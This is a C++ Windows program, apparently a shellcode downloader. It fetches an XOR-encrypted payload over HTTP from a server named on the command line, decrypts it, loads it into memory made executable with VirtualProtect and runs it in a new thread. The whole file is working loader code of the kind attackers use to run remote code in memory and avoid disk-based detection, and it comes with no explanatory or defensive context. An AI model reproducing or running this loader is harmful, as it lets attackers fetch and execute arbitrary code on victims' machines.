#include <windows.h>
#include <winhttp.h>
#include <cstdio>
#include <vector>
#include <iostream>
#include <cstring>
#include <string>

#pragma comment(lib,"winhttp.lib")

void PrintError(const char* function)
{
    std::cout << function << " [-] Failed: " << GetLastError() << std::endl;
}

void CloseAll (HINTERNET session, HINTERNET connection, HINTERNET request)
{
    if (request !=nullptr)
    {
        WinHttpCloseHandle(request);
    }

    if (connection != nullptr)
    {
        WinHttpCloseHandle(connection);
    }

    if (session != nullptr)
    {
        WinHttpCloseHandle(session);
    }
    
}

int wmain(int argc, wchar_t* argv[])
{
    if (argc != 5)
    {
        std::wcout << L"Usage: ./downloader.exe <server> <port> <path> <size>\n";
        return 1;
    }

    const wchar_t* serverAddress = argv[1];
    const WORD serverPort = static_cast<WORD>(
        std::stoul(std::wstring(argv[2]))
    );

    const wchar_t* httpCommand = L"GET";
    const wchar_t* resourcePath = argv[3];

    const DWORD payloadSize = static_cast<DWORD>(
        std::stoul(std::wstring(argv[4]))
    );

    constexpr unsigned char xorKey = 0x5A;

    if (payloadSize == 0 || payloadSize > 10 * 1024 * 1024)
    {
        std::cout << "[-] Invalid payload size" << std::endl;
        return 1;
    }

    HINTERNET session = WinHttpOpen(L"Downloader Test", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    if (session == nullptr)
    {
        PrintError("WinHttpOpen");
        return 1;
    }

    HINTERNET connection = WinHttpConnect(session, serverAddress, serverPort, 0);
    if (connection == nullptr)
    {
        PrintError("WinHttpConnect");
        CloseAll(session, nullptr, nullptr);
        return 1;
    }

    HINTERNET request = WinHttpOpenRequest(connection, httpCommand, resourcePath, nullptr, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, 0);
    if (request == nullptr)
    {
        PrintError("WinHttpOpenRequest");
        CloseAll(session, connection, nullptr);
        return 1;
    }

    if (!WinHttpSendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0))
    {
        PrintError("WinHttpSendRequest");
        CloseAll(session, connection, request);
        return 1;
    }

    if (!WinHttpReceiveResponse(request, nullptr))
    {
        PrintError("WinHttpReceiveResponse");
        CloseAll(session, connection, request);
        return 1;
    }

    DWORD statusCode = 0;
    DWORD sizeCode = sizeof(statusCode);

    if (!WinHttpQueryHeaders(request, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER, WINHTTP_HEADER_NAME_BY_INDEX, &statusCode, &sizeCode, WINHTTP_NO_HEADER_INDEX))
    {
        PrintError("WinHttpQueryHeaders");
        CloseAll(session, connection, request);
        return 1;
    }
    std::cout << "[+] HTTP status code: " << statusCode << std::endl;

    if (statusCode != 200)
    {
        std::cout << "[-] Unexpected status code" << std::endl;
        CloseAll(session, connection, request);
        return 1;
    }

    std::vector<unsigned char> encrypted(payloadSize);
    DWORD downloaded = 0;

    if(!WinHttpReadData(request, encrypted.data(), payloadSize, &downloaded))
    {
        PrintError("WinHttpReadData");
        CloseAll(session, connection, request);
        return 1;
    }

    if (downloaded != payloadSize)
    {
        std::cout << "[-] Unexpected payloadSize" << std::endl;
        std::cout << "[-] Expected payloadSize: " << payloadSize << std::endl;
        std::cout << "[-] Downloaded bytes of payload: " << downloaded << std::endl;
        CloseAll(session, connection, request);
        return 1;
    }

    std::cout << "[+] Downloaded bytes: " << downloaded << std::endl;

    std::printf ("First bytes: %02X %02X %02X %02X\n",
                static_cast<unsigned int>(encrypted[0]),
                static_cast<unsigned int>(encrypted[1]),
                static_cast<unsigned int>(encrypted[2]),
                static_cast<unsigned int>(encrypted[3]));

    std::cout << "[+] Encrypted payload received" << std::endl;

    std::vector<unsigned char> payload(downloaded);

    for(DWORD i=0; i<downloaded;i++)
    {
        payload[i] = encrypted[i] ^ xorKey;
    }
    std::printf ("Decrypted first bytes: %02X %02X %02X %02X\n",
                static_cast<unsigned int>(payload[0]),
                static_cast<unsigned int>(payload[1]),
                static_cast<unsigned int>(payload[2]),
                static_cast<unsigned int>(payload[3]));

    CloseAll(session, connection, request);

    void *mem;
    mem = VirtualAlloc (nullptr, payloadSize, MEM_RESERVE | MEM_COMMIT, PAGE_READWRITE);
    if (mem == nullptr)
    {
        PrintError("VirtualAlloc");
        return 1;
    }

    std::memcpy(mem, payload.data(), payloadSize);

    DWORD oldProtect = 0;
    if(!VirtualProtect (mem, payloadSize, PAGE_EXECUTE_READ, &oldProtect))
    {
        PrintError("VirtualProtect");
        VirtualFree(mem, 0, MEM_RELEASE);
        return 1;
    }

    HANDLE hThread = CreateThread (nullptr, 0, (LPTHREAD_START_ROUTINE)mem, nullptr, 0, nullptr);
    if (hThread == nullptr)
    {
        PrintError("CreateThread");
        VirtualFree(mem, 0, MEM_RELEASE);
        return 1;
    }

    WaitForSingleObject (hThread, INFINITE);
    CloseHandle (hThread);

    VirtualFree (mem, 0, MEM_RELEASE);

    return 0;
}